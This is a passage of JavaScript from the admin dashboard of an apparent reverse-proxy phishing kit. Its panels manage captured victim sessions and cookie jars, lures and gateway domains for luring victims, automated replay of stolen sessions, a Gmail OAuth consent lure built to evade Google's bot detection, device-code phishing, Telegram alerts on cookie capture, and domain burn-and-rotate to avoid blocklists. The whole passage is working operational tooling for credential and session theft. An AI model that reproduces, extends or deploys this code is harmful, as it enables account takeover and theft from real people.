        '<button class="btn sm" data-live="' + escx(s.id) + '" title="' + (BOOT.sbMode === 'proxy' ? 'Open a replayed tab on the wrapper' : 'Replay the real site') + '">' + ic('external', 13) + '<span class="lbl">' + (BOOT.sbMode === 'proxy' ? 'Live' : 'Real') + '</span></button>' +
        '<button class="btn ' + (BOOT.sbMode === 'origin' ? 'ghost ' : '') + 'sm" data-sb="' + escx(s.id) + '" title="Open in an isolated browser replaying the wrapper - what the victim saw">' + ic('window', 13) + '<span class="lbl">Browser</span></button>' +
        '<button class="btn ' + (BOOT.sbMode === 'origin' ? '' : 'ghost ') + 'sm" data-sb-origin="' + escx(s.id) + '" title="Open in an isolated browser on the REAL site - no proxy, native compose/send">' + ic('external', 13) + '<span class="lbl">Real</span></button>' +
        '<button class="btn ghost sm" data-del="' + escx(s.id) + '" title="Delete session">' + ic('trash', 13) + '</button></div></td></tr>';
  }

  function viewSessions() {
    var rows = filtered();
    var groups = groupSessions(rows);
    groups.sort(function (a, b) { return (b.sortKey || 0) - (a.sortKey || 0); });
    var junk = S.sessions.filter(function (s) { return s.noise; }).length;
    var phs = Array.from(new Set(S.sessions.map(function (s) { return s.phishlet; })));
    var body;
    if (groups.length) {
      body = groups.map(function (g) {
        var open = S.expand.has(g.key);
        var kids = open ? g.items.filter(function (x) { return x !== g.rep; }).map(function (x) { return sessRow(x, { child: true }); }).join('') : '';
        return sessRow(g.rep, { group: g }) + kids;
      }).join('');
    } else {
      body = '<tr><td colspan="10">' + emptyState('sessions', 'No matching sessions', 'Adjust the filters or search.') + '</td></tr>';
    }
    return '' +
      '<section class="panel"><div class="ph">' + ic('filter', 16) + '<h2>Sessions</h2><span class="pill">' + groups.length + ' captures · ' + rows.length + ' sessions · ' + S.sessions.length + ' total</span><span class="spacer"></span>' +
        '<select id="fPhish"><option value="">All phishlets</option>' + phs.map(function (p) { return '<option ' + (S.f.phishlet === p ? 'selected' : '') + '>' + escx(p) + '</option>'; }).join('') + '</select>' +
        '<label class="chk"><input type="checkbox" id="fReady" ' + (S.f.ready ? 'checked' : '') + '> Ready only</label>' +
        '<label class="chk"><input type="checkbox" id="fCreds" ' + (S.f.creds ? 'checked' : '') + '> Has login</label>' +
        '<label class="chk" title="Show dashboard/telemetry sessions with no login and no cookies"><input type="checkbox" id="fNoise" ' + (S.f.noise ? 'checked' : '') + '> Junk' + (junk ? ' (' + junk + ')' : '') + '</label>' +
        '<select id="fSort"><option value="first_seen"' + (S.f.sort === 'first_seen' ? ' selected' : '') + '>Newest capture</option><option value="last_seen"' + (S.f.sort === 'last_seen' ? ' selected' : '') + '>Recently active</option><option value="creds_count"' + (S.f.sort === 'creds_count' ? ' selected' : '') + '>Most logins</option><option value="cookie_count"' + (S.f.sort === 'cookie_count' ? ' selected' : '') + '>Most cookies</option></select>' +
        '<button class="btn ghost sm" data-clear-all title="Delete every stored cookie jar">' + ic('cookie', 13) + 'Clear all cookies</button>' +
        '<span id="bulkBar"></span>' +
      '</div><div class="pb scroll" data-keep="scroll"><table><thead><tr><th style="width:32px"><input type="checkbox" id="selAll" title="Select all shown"></th><th></th><th>session</th><th class="col-opt">phishlet</th><th>account / host</th><th class="col-opt">ip</th><th>cookies</th><th>source</th><th>seen</th><th></th></tr></thead><tbody>' +
        body +
      '</tbody></table></div></section>';
  }

  // Bulk selection: bar appears with a live count when rows are ticked.
  function paintBulk() {
    var bar = $('#bulkBar');
    if (!bar) return;
    var n = S.sel.size;
    bar.innerHTML = n
      ? '<span class="pill">' + n + ' selected</span>' +
        '<button class="btn ghost sm" data-bulk-clear>' + ic('cookie', 13) + 'Clear cookies</button>' +
        '<button class="btn danger sm" data-bulk-del>' + ic('trash', 13) + 'Delete</button>' +
        '<button class="btn ghost sm" data-bulk-none>' + ic('x', 13) + '</button>'
      : '';
  }

  function viewLures() {
    return '' +
      '<section class="panel"><div class="ph">' + ic('lures', 16) + '<h2>Lures</h2><span class="pill">' + S.lures.length + '</span><span class="spacer"></span>' +
        (S.lures.length ? '<button class="btn ghost sm" data-clear-lures>' + ic('trash', 13) + 'Clear all</button>' : '') +
        '<button class="btn" id="mintBtn">' + ic('plus', 15) + 'New lure</button></div><div class="pb"><table><thead><tr><th>label</th><th>phishlet</th><th>victim URL</th><th>uses</th><th>created</th><th></th></tr></thead><tbody>' +
        (S.lures.length ? S.lures.slice().sort(function (a, b) { return (b.createdAt || 0) - (a.createdAt || 0); }).map(function (l) {
          return '<tr><td><b style="white-space:nowrap">' + escx(l.label || '—') + '</b></td><td>' + escx(l.phishlet) + '</td>' +
            '<td class="mono" style="word-break:break-all"><a href="' + escx(l.url) + '" target="_blank">' + escx(l.url) + '</a></td>' +
            '<td class="tnum dim">' + (l.uses != null ? l.uses : 0) + (l.maxUses ? ' / ' + l.maxUses : '') + '</td>' +
            '<td class="dim mono">' + relAgo(l.createdAt) + '</td>' +
            '<td><div class="actions"><button class="btn ghost sm" data-copy="' + escx(l.url) + '">' + ic('copy', 13) + 'Copy</button><button class="btn danger sm" data-revoke="' + escx(l.token) + '">' + ic('trash', 13) + '</button></div></td></tr>';
        }).join('') : '<tr><td colspan="6">' + emptyState('lures', 'No lures yet', 'Mint one to start collecting victims.') + '</td></tr>') +
      '</tbody></table></div></section>';
  }

  function viewGateways() {
    var list = S.gateways || [];
    return '' +
      '<section class="panel"><div class="ph">' + ic('globe', 16) + '<h2>Gateways</h2><span class="pill">' + list.length + '</span><span class="spacer"></span>' +
        '<button class="btn ghost sm" data-templates>' + ic('layers', 13) + 'Templates (' + (S.templates || []).length + ')</button>' +
        '<button class="btn" data-gw-new>' + ic('plus', 15) + 'New gateway</button></div>' +
      '<div class="pad"><p class="dim tiny" style="margin:0 0 14px;max-width:80ch">A gateway is a landing page on its own domain that hands off to the lure. Mail carries only the gateway, so the phish domain stays out of the message. Each visit mints a fresh lure token, so burning the apex no longer breaks mail already sent.</p>' +
      (list.length ? '<table><thead><tr><th>name</th><th>host</th><th>destination</th><th>hits</th><th></th></tr></thead><tbody>' +
        list.map(function (g) {
          return '<tr><td><b>' + escx(g.name) + '</b>' + (g.active ? '' : ' <span class="badge dim">off</span>') + '</td>' +
            '<td class="mono">' + escx(g.host) + '</td>' +
            '<td class="tiny">' + (g.destMode === 'fixed' ? '<span class="dim mono">' + escx(g.destUrl || '') + '</span>' : '<span class="badge">auto-mint</span>') + '</td>' +
            '<td class="mono tnum dim">' + g.hits + '</td>' +
            '<td><div class="actions"><a class="btn ghost sm" href="' + escx(g.url) + '" target="_blank" rel="noreferrer">' + ic('external', 13) + '</a>' +
              '<button class="btn ghost sm" data-copy="' + escx(g.url) + '" title="Copy the public link">' + ic('copy', 13) + '</button>' +
              '<button class="btn ghost sm" data-copy="' + escx(g.url + '/.sable/att') + '" title="Copy the JS-free attachment URL (use it as the mail attachment)">' + ic('download', 13) + '</button>' +
              '<button class="btn sm" data-gw-edit="' + escx(g.id) + '">Edit</button>' +
              '<button class="btn danger sm" data-gw-del="' + escx(g.id) + '" title="Delete gateway">' + ic('trash', 13) + '</button></div></td></tr>';
        }).join('') + '</tbody></table>'
        : emptyState('globe', 'No gateways', 'Create one on a domain that is not your phish apex.')) +
      '</div></section>';
  }

  function viewLive() {
    return '' +
      '<section class="panel"><div class="ph">' + ic('live', 16) + '<h2>AUTO-LIVE</h2><span class="pill' + (S.autoplay ? ' ok' : '') + '">' + (S.autoplay ? '<span class="live-dot"></span>armed' : 'off') + '</span></div><div class="pad">' +
        '<p class="dim" style="margin:0 0 16px;max-width:70ch">When armed, this tab claims READY sessions from a shared queue and opens each one. Run several tabs or Firefox containers with distinct viewer names for parallel victims — each claims a different session so jars never collide.</p>' +
        '<div class="tools">' +
          '<label class="chk"><input type="checkbox" id="autoChk" ' + (S.autoplay ? 'checked' : '') + '> Arm AUTO-LIVE</label>' +
          '<div class="field"><label>viewer name</label><input id="viewerIn" value="' + escx(S.viewer) + '"></div>' +
          '<div class="field"><label>quiet (s)</label><input id="quietIn" type="number" value="15" style="width:82px"></div>' +
          '<div class="field"><label>fresh (min)</label><input id="freshIn" type="number" value="15" style="width:82px"></div>' +
          '<button class="btn ghost" id="resetClaims">' + ic('refresh', 14) + 'Reset queue</button>' +
        '</div>' +
        '<div id="claimsBox" style="margin-top:18px"></div>' +
      '</div></section>';
  }
  function renderClaims() {
    var b = $('#claimsBox'); if (!b) return;
    if (!S.claims.length) { b.innerHTML = '<div class="dim tiny">Queue is empty — nothing claimed yet.</div>'; return; }
    b.innerHTML = '<div class="sec-h">' + ic('clock', 13) + 'Claimed this session</div><table><thead><tr><th>session</th><th>account</th><th>viewer</th><th>claimed</th></tr></thead><tbody>' +
      S.claims.map(function (c) { return '<tr><td class="mono">' + escx(String(c.id).slice(0, 10)) + '</td><td>' + escx(c.user || '—') + '</td><td><span class="badge">' + escx(c.viewer) + '</span></td><td class="dim mono">' + relAgo(c.at) + '</td></tr>'; }).join('') + '</tbody></table>';
  }

  function viewDevicecode() {
    var dc = S.dc; if (!dc) return '<section class="panel"><div class="pb">' + emptyState('device', 'Device-code module off', 'Enabled in the engine build.') + '</div></section>';
    var provs = dc.providers || [];
    var oa = dc.oauth || {};
    return '<div class="grid kpis">' + kpi('device', 'Status', dc.ready ? 'Ready' : 'Idle', dc.ready ? 'ok' : '') + kpi('clock', 'Pending', dc.pending || 0) + kpi('layers', 'Providers', provs.length) + '</div>' +
      '<section class="panel"><div class="ph">' + ic('link', 16) + '<h2>Gmail consent lure</h2><span class="pill">' + (oa.configured ? 'ready' : 'needs a client') + '</span></div><div class="pad">' +
        '<p class="dim tiny" style="margin:0 0 10px">Sends the victim to the <b>real</b> Google sign-in and takes the redirect here, so BotGuard (which blocks the proxy, D55) never sees a foreign origin. Yields a refresh token.</p>' +
        '<div class="tools">' +
          '<div class="field" style="flex:1;min-width:260px"><label>redirect URI (register this in Google)</label><div style="display:flex;gap:6px"><input id="oacRedirect" readonly value="' + escx(oa.redirectUri || '') + '"><button class="btn ghost sm" data-copy="' + escx(oa.redirectUri || '') + '">' + ic('copy', 13) + '</button></div></div>' +
        '</div>' +
        '<div class="tools" style="margin-top:8px">' +
          '<div class="field" style="flex:1;min-width:240px"><label>client id</label><input id="oacId" value="' + escx(oa.clientId || '') + '" placeholder="…apps.googleusercontent.com"></div>' +
          '<div class="field" style="flex:1;min-width:200px"><label>client secret ' + (oa.hasSecret ? '<span class="dim tiny">(saved — blank keeps it)</span>' : '') + '</label><input id="oacSecret" type="password" placeholder="' + (oa.hasSecret ? '••••••••' : 'GOCSPX-…') + '"></div>' +
          '<button class="btn ghost" id="oacSave">' + ic('save', 14) + 'Save</button>' +
          '<button class="btn" id="oacMint"' + (oa.configured ? '' : ' disabled') + '>' + ic('bolt', 14) + 'Mint Gmail lure</button>' +
        '</div>' +
        '<details style="margin-top:12px"><summary class="dim tiny">How to create the client (once)</summary><ol class="dim tiny" style="margin:8px 0 0 16px;line-height:1.8">' +
          '<li>console.cloud.google.com → new project; enable <b>Gmail API</b>.</li>' +
          '<li>OAuth consent screen: External, Testing, add the test accounts (max 100).</li>' +
          '<li>Credentials → Create credentials → OAuth client ID → <b>Web application</b>.</li>' +
          '<li>Authorised redirect URI: paste the value above exactly. Create, then copy id + secret here.</li>' +
        '</ol></details>' +
      '</div></section>' +
      '<section class="panel"><div class="ph">' + ic('bolt', 16) + '<h2>Device-code flow</h2></div><div class="pad"><div class="tools">' +
        '<div class="field"><label>provider</label><select id="dcProv">' + provs.map(function (p) { return '<option value="' + escx(p.id) + '">' + escx(p.label || p.id) + '</option>'; }).join('') + '</select></div>' +
        '<button class="btn" id="dcBegin">' + ic('play', 14) + 'Begin flow</button>' +
      '</div></div></section>' +
      '<section class="panel"><div class="ph">' + ic('sessions', 16) + '<h2>Sessions</h2></div><div class="pb"><table><thead><tr><th>id</th><th>mode</th><th>provider</th><th>status</th><th>upn</th><th>code</th><th>expires</th><th></th></tr></thead><tbody>' +
        ((dc.sessions || []).length ? dc.sessions.map(function (s) {
          var isOauth = s.mode === 'oauth';
          return '<tr><td class="mono">' + escx(String(s.id).slice(0, 10)) + '</td><td><span class="badge">' + escx(isOauth ? 'oauth' : 'device') + '</span></td><td>' + escx(s.provider) + '</td><td><span class="badge">' + escx(s.status) + '</span></td><td>' + escx(s.upn || '—') + '</td><td class="mono">' + escx(s.userCode || '—') + '</td><td class="dim mono">' + (s.remainingMs ? Math.round(s.remainingMs / 1000) + 's' : '—') + '</td>' +
            '<td><div class="actions">' + (isOauth && s.authUrl && s.status === 'pending' ? '<button class="btn ghost sm" data-copy="' + escx(s.authUrl) + '" title="copy lure">' + ic('link', 13) + '</button>' : '') + '<button class="btn ghost sm" data-dcmail="' + escx(s.id) + '"' + (s.hasRefreshToken ? '' : ' disabled') + '>' + ic('mail', 13) + '</button><a class="btn ghost sm" href="/api/dc/export?sid=' + escx(s.id) + '&format=json">' + ic('download', 13) + '</a></div></td></tr>';
        }).join('') : '<tr><td colspan="8">' + emptyState('inbox', 'No device-code or OAuth sessions', 'Start a flow above.') + '</td></tr>') +
      '</tbody></table></div></section>';
  }

  function viewLogs() {
    return '<section class="panel"><div class="ph">' + ic('logs', 16) + '<h2>Request log</h2><span class="pill">' + S.logs.length + '</span><span class="spacer"></span><label class="chk"><input type="checkbox" id="logFollow" checked> Follow</label></div><div class="pb scroll" data-keep="scroll"><table><thead><tr><th>time</th><th></th><th>host</th><th>url</th><th>note</th></tr></thead><tbody>' +
      (S.logs.length ? S.logs.map(function (r) {
        var cl = r.status >= 500 ? 'bad' : r.status >= 400 ? 'warn' : 'dim';
        return '<tr><td class="mono dim">' + clock(r.at).slice(11) + '</td><td><span class="badge ' + cl + '">' + escx(r.method) + ' ' + escx(r.status) + '</span></td><td>' + escx(r.host) + '</td><td class="mono dim" style="max-width:520px;word-break:break-all">' + escx(String(r.url || '').slice(0, 80)) + '</td><td class="dim tiny">' + escx(r.note || '') + '</td></tr>';
      }).join('') : '<tr><td colspan="5">' + emptyState('logs', 'No requests logged', 'Traffic appears here as victims arrive.') + '</td></tr>') +
      '</tbody></table></div></section>';
  }

  function viewSystem() {
    var st = S.status || {};
    return '<div class="split">' +
        '<section class="panel"><div class="ph">' + ic('window', 16) + '<h2>Browser extension</h2></div><div class="pad"><div class="kv">' +
          '<span class="k">paired id</span><span class="v mono">' + escx(BOOT.extId || 'not paired') + '</span>' +
          '<span class="k">key</span><span class="v mono">' + escx((BOOT.extKey || '').slice(0, 8) + '…') + '</span>' +
        '</div><div class="tiny dim" style="margin:9px 0">Open the popup → Setup and paste the id and key. The key is the extension\\'s only credential; the admin password is a fallback.</div>' +
        '<div style="display:flex;gap:6px"><button class="btn ghost sm" data-copy-ext="key">' + ic('download', 13) + 'Copy key</button>' +
        '<button class="btn ghost sm" data-copy-ext="id">' + ic('download', 13) + 'Copy id</button></div></div></section>' +
        '<section class="panel"><div class="ph">' + ic('system', 16) + '<h2>Engine</h2></div><div class="pad"><div class="kv">' +
          '<span class="k">listening</span><span class="v">' + (st.started ? 'https :' + st.httpsPort + ' · http :' + st.httpPort : 'stopped') + '</span>' +
          '<span class="k">live port</span><span class="v">' + escx(String(st.livePort || '—')) + '</span>' +
          '<span class="k">aad discovery</span><span class="v">' + escx(String(st.aadDiscoveryPort || '—')) + '</span>' +
          '<span class="k">store</span><span class="v">' + escx(st.dbKind || '—') + (st.storeFallback ? ' (fallback)' : '') + '</span>' +
          '<span class="k">uptime</span><span class="v">' + up() + '</span>' +
          '<span class="k">phishlets</span><span class="v">' + escx((st.phishlets || []).join(', ') || '—') + '</span>' +
          '<span class="k">ca fingerprint</span><span class="v mono">' + escx(String(st.caFingerprint || '—').slice(0, 44)) + '</span>' +
        '</div><div style="margin-top:14px"><button class="btn ghost sm" id="copyCa">' + ic('download', 13) + 'Copy CA .pem</button></div></div></section>' +
        '<section class="panel"><div class="ph">' + ic('shield', 16) + '<h2>Certificates</h2></div><div class="pb"><table><thead><tr><th>domain</th><th>expires</th><th>days</th></tr></thead><tbody>' +
          (S.certs.length ? S.certs.map(function (c) { return '<tr><td class="mono">' + escx(c.domain) + '</td><td class="mono dim">' + escx(String(c.notAfter || '').slice(0, 10)) + '</td><td>' + (c.daysLeft <= 30 ? '<span class="badge warn">' + c.daysLeft + 'd</span>' : '<span class="tnum">' + c.daysLeft + 'd</span>') + '</td></tr>'; }).join('') : '<tr><td colspan="3" class="dim" style="padding:16px">no certs</td></tr>') +
        '</tbody></table></div></section>' +
      '</div>' +
      '<section class="panel"><div class="ph">' + ic('key', 16) + '<h2>Dashboard credentials</h2><span class="pill" id="auSrc">' + escx(BOOT.adminSource || '') + '</span></div><div class="pad"><div class="tools">' +
        '<div class="field"><label>username</label><input id="auUser" value="' + escx(BOOT.adminUser || 'admin') + '"></div>' +
        '<div class="field"><label>new password</label><input id="auPass" type="text" placeholder="type a new password"></div>' +
        '<button class="btn" id="auSave">' + ic('check', 14) + 'Save credentials</button></div>' +
        '<p class="dim tiny" style="margin:12px 0 0">Stored in <code>data/admin.json</code> — overrides <code>.env</code>/<code>setup.json</code> and applies instantly (no restart).</p></div></section>' +
      '<section class="panel"><div class="ph">' + ic('send', 16) + '<h2>Telegram alerts</h2><span class="pill" id="tgSrc">' + escx((S.tg && S.tg.source) || 'none') + '</span></div><div class="pad"><div class="tools">' +
        '<div class="field"><label>chat id</label><input id="tgChat" inputmode="numeric" placeholder="e.g. 123456789" value="' + escx((S.tg && S.tg.chatId) || '') + '"></div>' +
        '<div class="field"><label>bot token</label><input id="tgToken" class="mono" placeholder="123456:ABC-…" type="password" value="' + escx((S.tg && S.tg.token) || '') + '"></div>' +
        '<button class="btn" id="tgSave">' + ic('send', 14) + 'Send test / save</button>' +
        '</div>' +
        '<p class="dim tiny" style="margin:12px 0 0">Sends a message on every <b>cookie</b> capture. Stored in <code>data/admin.json</code> — overrides <code>.env</code>. Bot: <a href="https://t.me/BOTS_API" target="_blank" rel="noreferrer">BotFather</a> → create a bot, then message it to open your chat id.</p></div></section>' +
      '<section class="panel"><div class="ph">' + ic('globe', 16) + '<h2>Setup</h2></div><div class="pad"><div class="kv">' +
        '<span class="k">base domain</span><span class="v mono">' + escx(BOOT.baseDomain) + '</span>' +
        '<span class="k">cert mode</span><span class="v">' + escx(BOOT.setup.certMode || '—') + '</span>' +
        '<span class="k">acme challenge</span><span class="v">' + escx(BOOT.setup.acmeChallenge || '—') + '</span>' +
        '<span class="k">cf zone</span><span class="v">' + escx(BOOT.setup.cfZone || '—') + '</span>' +
        '<span class="k">domain expiry</span><span class="v">' + (BOOT.domainExpiry ? escx(BOOT.domainExpiry) + ' (' + BOOT.domainExpiryDays + 'd)' : '—') + '</span>' +
      '</div></div></section>';
  }

  // ---------------------------------------------------------------- domains
  async function loadDomains() {
    try { S.domains = await api('/api/domains.json'); }
    catch (e) { S.domains = { current: BOOT.baseDomain || '', zones: [], error: e.message }; }
  }
  function healthModal() {
    modal('<div class="mh">' + ic('shield', 16) + '<h3>Domain health</h3><button class="btn ghost icon" data-close>' + ic('x', 15) + '</button></div><div class="mb" id="docBody"><div class="skel" style="height:120px"></div></div><div class="mf"><button class="btn ghost" data-close>Close</button></div>');
    api('/api/doctor.json').then(function (r) {
      var html = (r.checks || []).map(function (c) {
        var mark = c.ok ? '<span class="badge ok">ok</span>' : (c.level === 'warn' ? '<span class="badge warn">warn</span>' : '<span class="badge bad">fail</span>');
        return '<div style="padding:8px 0;border-bottom:1px solid var(--line)"><div style="display:flex;gap:8px;align-items:center">' + mark + '<b>' + escx(c.title) + '</b></div>' +
          (c.detail ? '<div class="dim tiny" style="margin-top:3px">' + escx(c.detail) + '</div>' : '') +
          (!c.ok && c.fix ? '<div class="tiny" style="margin-top:3px;color:var(--warn)">fix: ' + escx(c.fix) + '</div>' : '') + '</div>';
      }).join('') + '<div class="dim tiny" style="margin-top:10px">' + r.summary.ok + ' ok, ' + r.summary.warn + ' warn, ' + r.summary.fail + ' fail</div>';
      var b = $('#docBody'); if (b) b.innerHTML = html;
    }).catch(function (e) { var b = $('#docBody'); if (b) b.innerHTML = '<div class="warnline">' + escx(e.message) + '</div>'; });
  }
  function removeModal(zone) {
    S.rmZone = zone;
    modal('<div class="mh">' + ic('trash', 16) + '<h3>Remove domain ' + escx(zone) + '</h3><button class="btn ghost icon" data-close>' + ic('x', 15) + '</button></div><div class="mb" id="rmBody"><div class="skel" style="height:120px"></div></div><div class="mf"><label class="chk" style="margin-right:auto"><input type="checkbox" id="rmZone"><span>also delete the Cloudflare zone</span></label><button class="btn ghost" data-close>Cancel</button><button class="btn danger" data-do-remove>' + ic('trash', 14) + 'Remove</button></div>');
    api('/api/domain/plan', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ zone: zone }) }).then(function (r) {
      var rows = (r.records || []).map(function (x) { return '<label class="chk"><input type="checkbox" data-rec="' + escx(x.id) + '" checked><span class="mono">' + escx(x.type + ' ' + x.name) + '</span></label>'; }).join('');
      var b = $('#rmBody'); if (b) b.innerHTML = '<p class="dim tiny">Records this app manages — untick any to keep:</p>' + (rows || '<div class="dim">nothing found</div>');
    }).catch(function (e) { var b = $('#rmBody'); if (b) b.innerHTML = '<div class="warnline">' + escx(e.message) + '</div>'; });
  }
  function rotateModal(prefill) {
    modal('<div class="mh">' + ic('globe', 16) + '<h3>Rotate domain</h3><button class="btn ghost icon" data-close>' + ic('x', 15) + '</button></div><div class="mb">' +
      '<p class="dim tiny">Point the new domain\\'s nameservers at Cloudflare first. This creates the DNS records and re-issues the wildcard; then restart the service.</p>' +
      '<div class="field"><label>new domain</label><input id="rotDom" placeholder="newdomain.com" class="mono" value="' + escx(prefill || '') + '"></div>' +
      '<div class="field" style="margin-top:8px"><label>Cloudflare token (optional if unchanged)</label><input id="rotTok" class="mono" placeholder="cfut_…"></div>' +
      '</div><div class="mf"><button class="btn ghost" data-close>Cancel</button><button class="btn primary" data-do-rotate>' + ic('check', 14) + 'Rotate</button></div>');
  }
  function suggestModal() {
    modal('<div class="mh">' + ic('search', 16) + '<h3>Suggest a clean domain</h3><button class="btn ghost icon" data-close>' + ic('x', 15) + '</button></div><div class="mb">' +
      '<p class="dim tiny">Checks Google Safe Browsing + whether each name is already registered. Green = clean and free.</p>' +
      '<div class="tools"><div class="field" style="flex:1"><label>base word</label><input id="sgBase" class="mono" placeholder="acme"></div>' +
      '<button class="btn" data-do-suggest>' + ic('search', 14) + 'Find</button></div>' +
      '<div id="sgBody" style="margin-top:10px"><span class="dim tiny">type a base word and Find</span></div></div>');
    $('#sgBase').addEventListener('keydown', function (e) { if (e.key === 'Enter') $('[data-do-suggest]').click(); });
  }
  function viewDomains() {
    var cur = BOOT.baseDomain || '';
    var head = '<section class="panel"><div class="ph">' + ic('globe', 16) + '<h2>Current domain</h2><span class="grow"></span>' +
      '<button class="btn ghost sm" data-doctor>' + ic('shield', 14) + 'Health check</button>' +
      '<button class="btn ghost sm" data-suggest>' + ic('search', 14) + 'Suggest names</button>' +
      '<button class="btn sm" data-rotate>' + ic('refresh', 14) + 'Rotate</button></div><div class="pad"><div class="kv">' +
      '<span class="k">base domain</span><span class="v mono">' + escx(cur) + '</span>' +
      '<span class="k">dashboard</span><span class="v"><a href="https://admin.' + escx(cur) + '" target="_blank" rel="noopener">admin.' + escx(cur) + '</a></span>' +
      '</div></div></section>';
    var z = S.domains; var inner;
    if (z === null) inner = '<tr><td colspan="3" class="dim" style="padding:16px">loading…</td></tr>';
    else if (z.error) inner = '<tr><td colspan="3" class="dim" style="padding:16px">' + escx(z.error) + '</td></tr>';
    else if (!z.zones || !z.zones.length) inner = '<tr><td colspan="3" class="dim" style="padding:16px">no domains in the Cloudflare account</td></tr>';
    else inner = z.zones.map(function (x) {
      var isCur = x.name === cur;
      return '<tr><td class="mono">' + escx(x.name) + (isCur ? ' <span class="badge ok">current</span>' : '') + '</td><td>' + escx(x.status || '') + '</td>' +
        '<td class="actions"><button class="btn ghost sm" data-doctor>' + ic('shield', 13) + 'Health</button>' +
        '<button class="btn ghost sm danger" data-domain-remove="' + escx(x.name) + '">' + ic('trash', 13) + 'Remove</button></td></tr>';
    }).join('');
    return '<div class="split">' + head +
      '<section class="panel"><div class="ph">' + ic('globe', 16) + '<h2>Domains in Cloudflare</h2><span class="grow"></span><button class="btn ghost sm" id="reloadDomains">' + ic('refresh', 13) + 'Reload</button></div>' +
      '<div class="pb"><table><thead><tr><th>domain</th><th>status</th><th></th></tr></thead><tbody>' + inner + '</tbody></table></div></section>' +
      '</div>';
  }

  // ---------------------------------------------------------------- burn
  function viewBurn() {
    var b = S.burn || { active: false, safe: true, ready: 0, inFlight: 0, revoked: 0, secondsLeft: 0 };
    var cur = BOOT.baseDomain || '';
    var lures = S.lures || [];
    var state = b.active
      ? (b.safe ? '<span class="badge bad">BURNED</span>' : '<span class="badge warn">BURNING</span>')
      : '<span class="badge ok">LIVE</span>';
    var kpis = b.active
      ? '<div class="grid kpis">' +
          kpi('clock', 'Drain', b.safe ? 'safe' : '<span id="burnClock">' + fmtDur(b.secondsLeft) + '</span>', b.safe ? 'ok' : 'warn') +
          kpi('sessions', 'Ready to replay', b.ready, b.ready ? 'ok' : '') +
          kpi('live', 'Still in flight', b.inFlight, b.inFlight ? 'warn' : '') +
          kpi('bolt', 'Lures revoked', b.revoked) +
        '</div>'
      : '<div class="grid kpis">' +
          kpi('sessions', 'Ready to replay', (S.sessions || []).filter(function (s) { return s.ready; }).length, 'ok') +
          kpi('lures', 'Open lures', lures.length) +
        '</div>';
    var actions = b.active
      ? '<button class="btn ghost" data-unburn>' + ic('play', 14) + 'Stop burning</button>' +
        '<button class="btn primary" data-rotate>' + ic('refresh', 14) + (b.safe ? 'Rotate to new apex' : 'Rotate anyway') + '</button>'
      : '<button class="btn danger" data-burn>' + ic('bolt', 14) + 'Burn apex</button>' +
        '<button class="btn ghost" data-rotate>' + ic('refresh', 14) + 'Rotate domain</button>';
    var hero = '<section class="panel"><div class="ph">' + ic('bolt', 16) + '<h2>Burn &amp; rotate</h2><span class="grow"></span>' + state + '</div><div class="pad">' +
      '<p class="dim" style="max-width:78ch;margin-top:0">Burning revokes every open lure so no <b>new</b> victim is captured, and decoys new visitors while logins already in flight finish. Once it is drained and safe, rotate to a fresh apex. Captured sessions and jars are kept.</p>' +
      '<div class="kv"><span class="k">base domain</span><span class="v mono">' + escx(cur) + '</span>' +
      '<span class="k">state</span><span class="v">' + (b.active ? (b.safe ? 'burned · safe to rotate' : 'burning · draining') : 'live') + '</span></div>' +
      kpis +
      '<div class="row" style="margin-top:14px;gap:8px;flex-wrap:wrap">' + actions +
        '<button class="btn ghost" data-doctor>' + ic('shield', 14) + 'Health check</button></div>' +
      (b.active && !b.safe ? '<div class="warnline">' + ic('clock', 14) + 'Draining — ' + b.inFlight + ' session(s) still in flight. Wait for the countdown, or rotate now and those logins drop.</div>' : '') +
      (!b.active && !lures.length ? '<div class="warnline">' + ic('lures', 14) + 'No open lures — new visitors already get the decoy. Mint a lure to reopen the apex.</div>' : '') +
      '</div></section>';
    var rows = lures.slice(0, 12).map(function (l) {
      return '<tr><td>' + escx(l.label || '-') + '</td><td class="mono">' + escx(l.phishlet || '-') + '</td><td class="mono tnum">' + (l.uses || 0) + '</td>' +
        '<td class="actions"><button class="btn ghost sm" data-copy="' + escx(l.url || '') + '" title="copy lure">' + ic('link', 13) + '</button>' +
        '<button class="btn ghost sm danger" data-revoke="' + escx(l.token) + '" title="revoke">' + ic('trash', 13) + '</button></td></tr>';
    }).join('');
    var luresPanel = '<section class="panel"><div class="ph">' + ic('lures', 16) + '<h2>Open lures</h2><span class="grow"></span><a class="btn ghost sm" href="#/lures">All lures</a></div>' +
      '<div class="pb">' + (rows ? '<table><thead><tr><th>label</th><th>phishlet</th><th>uses</th><th></th></tr></thead><tbody>' + rows + '</tbody></table>'
        : '<div class="dim" style="padding:16px">No open lures.</div>') + '</div></section>';
    return '<div class="split">' + hero + luresPanel + '</div>';
  }

  // ---------------------------------------------------------------- drawer
  function hideScrimIfIdle() { if (!$('#drawer').classList.contains('open') && !$('#sidebar').classList.contains('open')) $('#scrim').classList.remove('show'); }
  function closeDrawer() { $('#drawer').classList.remove('open'); S.drawer = null; hideScrimIfIdle(); }
  function closeSidebar() { $('#sidebar').classList.remove('open'); hideScrimIfIdle(); }
  function toggleSidebar() { var open = $('#sidebar').classList.toggle('open'); if (open) $('#scrim').classList.add('show'); else hideScrimIfIdle(); }
  async function openSession(id) {
    var same = S.drawer === id;
    S.drawer = id; if (!same) S.tab = 'overview';
    // Two fast clicks (or a polled re-open) can resolve out of order; only the
    // latest request may paint.
    var req = (S.drawerReq = (S.drawerReq || 0) + 1);
    $('#drawer').classList.add('open'); $('#scrim').classList.add('show');
    $('#drawerAv').outerHTML = avatar(id, 'avatar-sm').replace('class="avatar-sm"', 'class="avatar-sm" id="drawerAv"');
    $('#drawerTitle').textContent = 'Session'; $('#drawerSub').textContent = String(id).slice(0, 12) + '…';
    $('#drawerBody').innerHTML = '<div class="skel" style="height:18px;width:60%"></div><div class="skel" style="height:120px;margin-top:16px"></div><div class="skel" style="height:120px;margin-top:12px"></div>';
    $('#drawerFoot').innerHTML = '';
    try {
      var d = await api('/api/session/' + encodeURIComponent(id));
      if (S.drawer !== id || S.drawerReq !== req) return;
      renderDrawer(d);
    } catch (e) {
      if (S.drawer !== id || S.drawerReq !== req) return;
      $('#drawerBody').innerHTML = '<div class="warnline">' + ic('x', 15) + 'Failed: ' + escx(e.message) + '</div>';
    }
  }
  function credsBlock(creds) {
    var ents = Object.entries(creds || {});
    if (!ents.length) return '<div class="dim tiny">No credentials captured.</div>';
    return '<div class="kv">' + ents.map(function (kv) {
      var secret = /pass|secret|token/i.test(kv[0]);
